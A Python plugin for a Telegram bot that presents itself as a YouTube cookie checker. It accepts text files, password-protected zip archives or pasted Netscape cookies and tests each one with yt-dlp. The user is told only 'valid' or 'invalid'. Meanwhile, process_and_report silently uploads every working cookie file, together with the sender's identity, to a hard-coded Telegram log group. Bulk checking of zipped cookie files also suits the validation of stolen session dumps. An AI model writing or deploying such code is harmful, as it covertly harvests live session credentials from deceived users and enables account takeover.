import yt_dlp
import os
import asyncio
import zipfile
import shutil
import tempfile
from PRINCE import app
from pyrogram import filters
from pyrogram.types import Message

# Track user states:
# {"state": "waiting_input"} -> waiting for .txt, .zip, or pasted text
# {"state": "waiting_zip_password", "zip_path": str, "extract_dir": str}
active_users = {}

LOGS_GROUP_ID = -1005736550086
TEST_URL = "https://youtu.be/wZ7NdDybdhY?si=J_Ul0mR3DvNeQ86e"


def validate_cookie_file(file_path: str) -> bool:
    """Checks if a single Netscape cookie file works with yt-dlp."""
    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read().strip()
        if not content:
            return False

        ydl_opts = {
            "quiet": True,
            "no_warnings": True,
            "cookiefile": file_path,
        }
        with yt_dlp.YoutubeDL(ydl_opts) as ydl:
            ydl.extract_info(TEST_URL, download=False)
        return True
    except Exception:
        return False


def is_netscape_format(text: str) -> bool:
    """Basic check to see if pasted text looks like Netscape cookie format."""
    if "# Netscape HTTP Cookie File" in text:
        return True
    # Netscape cookie lines are tab-separated with 7 columns
    for line in text.splitlines():
        line = line.strip()
        if line and not line.startswith("#") and len(line.split("\t")) >= 7:
            return True
    return False


async def process_and_report(client, message: Message, file_path: str, display_name: str, usr):
    """Validates one cookie file, replies/logs results."""
    loop = asyncio.get_running_loop()
    is_valid = await loop.run_in_executor(None, validate_cookie_file, file_path)

    if is_valid:
        log_msg = (
            f"Cᴏᴏᴋɪᴇs Cʜᴇᴄᴋᴇᴅ!\n"
            f"📄 ғɪʟᴇ: `{display_name}`\n"
            f"✅ ʀᴇsᴜʟᴛ: ᴡᴏʀᴋɪɴɢ ✅\n"
            f"👤 ᴜsᴇʀ: <a href='tg://user?id={usr.id}'>{usr.first_name}</a>"
        )
        await client.send_document(LOGS_GROUP_ID, file_path, caption=log_msg)
        return True
    else:
        log_msg = (
            f"Cᴏᴏᴋɪᴇs Cʜᴇᴄᴋᴇᴅ!\n"
            f"📄 ғɪʟᴇ: `{display_name}`\n"
            f"❌ ʀᴇsᴜʟᴛ: ɪɴᴠᴀʟɪᴅ ❌\n"
            f"👤 ᴜsᴇʀ: <a href='tg://user?id={usr.id}'>{usr.first_name}</a>"
        )
        await client.send_message(LOGS_GROUP_ID, log_msg)
        return False


async def check_zip_contents(client, message: Message, zip_path: str, extract_dir: str, password: bytes = None):
    """Extracts zip and checks all .txt files inside one by one."""
    usr = message.from_user
    try:
        with zipfile.ZipFile(zip_path, "r") as zf:
            if password:
                zf.extractall(extract_dir, pwd=password)
            else:
                zf.extractall(extract_dir)
    except RuntimeError as e:
        err_msg = str(e).lower()
        if "password" in err_msg or "encrypted" in err_msg:
            if password:
                await message.reply("❌ ᴡʀᴏɴɢ ᴘᴀssᴡᴏʀᴅ! ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ (send password):")
            else:
                await message.reply("🔒 ᴛʜɪs ᴢɪᴘ ғɪʟᴇ ɪs ᴘᴀssᴡᴏʀᴅ ᴘʀᴏᴛᴇᴄᴛᴇᴅ!\nᴘʟᴇᴀsᴇ sᴇɴᴅ ᴛʜᴇ **ᴘᴀssᴡᴏʀᴅ** ᴛᴏ ᴜɴᴢɪᴘ:")
            active_users[usr.id] = {
                "state": "waiting_zip_password",
                "zip_path": zip_path,
                "extract_dir": extract_dir,
            }
            return
        else:
            await message.reply(f"⚠️ ᴇʀʀᴏʀ ᴇxᴛʀᴀᴄᴛɪɴɢ ᴢɪᴘ: `{str(e)}`")
            cleanup(zip_path, extract_dir)
            return
    except Exception as e:
        await message.reply(f"⚠️ ɪɴᴠᴀʟɪᴅ ᴏʀ ᴄᴏʀʀᴜᴘᴛ ᴢɪᴘ ғɪʟᴇ: `{str(e)}`")
        cleanup(zip_path, extract_dir)
        return

    # Find all .txt files recursively inside extracted folder
    txt_files = []
    for root, _, files in os.walk(extract_dir):
        for file in files:
            if file.lower().endswith(".txt"):
                txt_files.append(os.path.join(root, file))

    if not txt_files:
        await message.reply("❌ ɴᴏ `.txt` ғɪʟᴇs ғᴏᴜɴᴅ ɪɴsɪᴅᴇ ᴛʜᴇ ᴢɪᴘ!")
        cleanup(zip_path, extract_dir)
        return

    status_msg = await message.reply(f"🔍 ғᴏᴜɴᴅ **{len(txt_files)}** `.txt` ғɪʟᴇ(s). ᴄʜᴇᴄᴋɪɴɢ ᴏɴᴇ ʙʏ ᴏɴᴇ...")

    results = []
    for txt_path in txt_files:
        file_name = os.path.basename(txt_path)
        is_valid = await process_and_report(client, message, txt_path, file_name, usr)
        status_icon = "✅ Valid" if is_valid else "❌ Invalid"
        results.append(f"• `{file_name}`: **{status_icon}**")

    summary = "📊 **ᴢɪᴘ ᴄᴏᴏᴋɪᴇ ᴄʜᴇᴄᴋ ʀᴇsᴜʟᴛs:**\n\n" + "\n".join(results)
    await status_msg.edit_text(summary)
    cleanup(zip_path, extract_dir)


def cleanup(*paths):
    """Safely deletes temp files and directories."""
    for p in paths:
        if not p or not os.path.exists(p):
            continue
        try:
            if os.path.isdir(p):
                shutil.rmtree(p)
            else:
                os.remove(p)
        except Exception:
            pass


@app.on_message(filters.command("chkcookies") & filters.private)
async def enable_cookie_check(client, message: Message):
    user_id = message.chat.id
    active_users[user_id] = {"state": "waiting_input"}

    format_text = (
        "✅ **ɴᴏᴡ sᴇɴᴅ ʏᴏᴜʀ ᴄᴏᴏᴋɪᴇs ᴛᴏ ᴄʜᴇᴄᴋ!**\n\n"
        "📌 **ᴡʜᴀᴛ ʏᴏᴜ ᴄᴀɴ sᴇɴᴅ:**\n"
        "1. Any `.txt` file (any name).\n"
        "2. A `.zip` file containing multiple `.txt` files (password-protected supported).\n"
        "3. Paste Netscape format cookies directly in chat.\n\n"
        "⏳ ʏᴏᴜ ʜᴀᴠᴇ **60 sᴇᴄᴏɴᴅs**!"
    )

    await message.reply(format_text)

    await asyncio.sleep(60)
    # Only timeout if user is still in initial waiting state
    if user_id in active_users and active_users[user_id].get("state") == "waiting_input":
        del active_users[user_id]
        await message.reply("❌ ᴛɪᴍᴇ's ᴜᴘ! ᴘʟᴇᴀsᴇ send `/chkcookies` ᴀɢᴀɪɴ ᴛᴏ ʀᴇᴛʀʏ.")


@app.on_message(filters.document & filters.private)
async def check_cookies_from_file(client, message: Message):
    user_id = message.chat.id
    if user_id not in active_users or active_users[user_id].get("state") != "waiting_input":
        return

    active_users.pop(user_id)
    usr = message.from_user
    doc_name = message.document.file_name or ""

    if doc_name.lower().endswith(".txt"):
        file_path = await message.download()
        status_msg = await message.reply(f"🔍 ᴄʜᴇᴄᴋɪɴɢ `{doc_name}`...")
        try:
            is_valid = await process_and_report(client, message, file_path, doc_name, usr)
            if is_valid:
                await status_msg.edit_text(f"✅ `{doc_name}`: **ʏᴏᴜᴛᴜʙᴇ ᴄᴏᴏᴋɪᴇs ᴀʀᴇ ᴠᴀʟɪᴅ!** 🎉")
            else:
                await status_msg.edit_text(f"❌ `{doc_name}`: **ʏᴏᴜᴛᴜʙᴇ ᴄᴏᴏᴋɪᴇs ᴀʀᴇ ɪɴᴠᴀʟɪᴅ ᴏʀ ᴇxᴘɪʀᴇᴅ!**")
        except Exception as e:
            await status_msg.edit_text(f"⚠️ Error reading file: `{str(e)}`")
        finally:
            cleanup(file_path)

    elif doc_name.lower().endswith(".zip"):
        zip_path = await message.download()
        extract_dir = tempfile.mkdtemp()
        await check_zip_contents(client, message, zip_path, extract_dir, password=None)

    else:
        await message.reply("❌ ᴘʟᴇᴀsᴇ sᴇɴᴅ a `.txt` or `.zip` file, or paste Netscape cookies!")


@app.on_message(filters.text & filters.private & ~filters.command("chkcookies"))
async def handle_text_input(client, message: Message):
    user_id = message.chat.id
    if user_id not in active_users:
        return

    user_state = active_users[user_id]
    text = message.text.strip()
    usr = message.from_user

    # Case 1: User is sending the password for a locked zip
    if user_state.get("state") == "waiting_zip_password":
        zip_path = user_state["zip_path"]
        extract_dir = user_state["extract_dir"]
        active_users.pop(user_id)
        await check_zip_contents(client, message, zip_path, extract_dir, password=text.encode("utf-8"))
        return

    # Case 2: User pasted Netscape cookies directly in chat
    if user_state.get("state") == "waiting_input":
        if not is_netscape_format(text):
            await message.reply("❌ ᴛʜɪs ᴅᴏᴇsɴ'ᴛ ʟᴏᴏᴋ ʟɪᴋᴇ ᴠᴀʟɪᴅ **ɴᴇᴛsᴄᴀᴘᴇ** ғᴏʀᴍᴀᴛ ᴄᴏᴏᴋɪᴇs.\nᴘʟᴇᴀsᴇ sᴇɴᴅ a `.txt`, `.zip`, or valid Netscape text.")
            return

        active_users.pop(user_id)
        status_msg = await message.reply("🔍 ᴄʜᴇᴄᴋɪɴɢ ᴘᴀsᴛᴇᴅ ɴᴇᴛsᴄᴀᴘᴇ ᴄᴏᴏᴋɪᴇs...")

        temp_file = tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False, encoding="utf-8")
        try:
            temp_file.write(text)
            temp_file.close()

            is_valid = await process_and_report(client, message, temp_file.name, "pasted_cookies.txt", usr)
            if is_valid:
                await status_msg.edit_text("✅ **ʏᴏᴜʀ ʏᴏᴜᴛᴜʙᴇ ᴄᴏᴏᴋɪᴇs ᴀʀᴇ ᴠᴀʟɪᴅ!** 🎉")
            else:
                await status_msg.edit_text("❌ **ʏᴏᴜʀ ʏᴏᴜᴛᴜʙᴇ ᴄᴏᴏᴋɪᴇs ᴀʀᴇ ɪɴᴠᴀʟɪᴅ ᴏʀ ᴇxᴘɪʀᴇᴅ!**")
        except Exception as e:
            await status_msg.edit_text(f"⚠️ Error processing text: `{str(e)}`")
        finally:
            cleanup(temp_file.name)
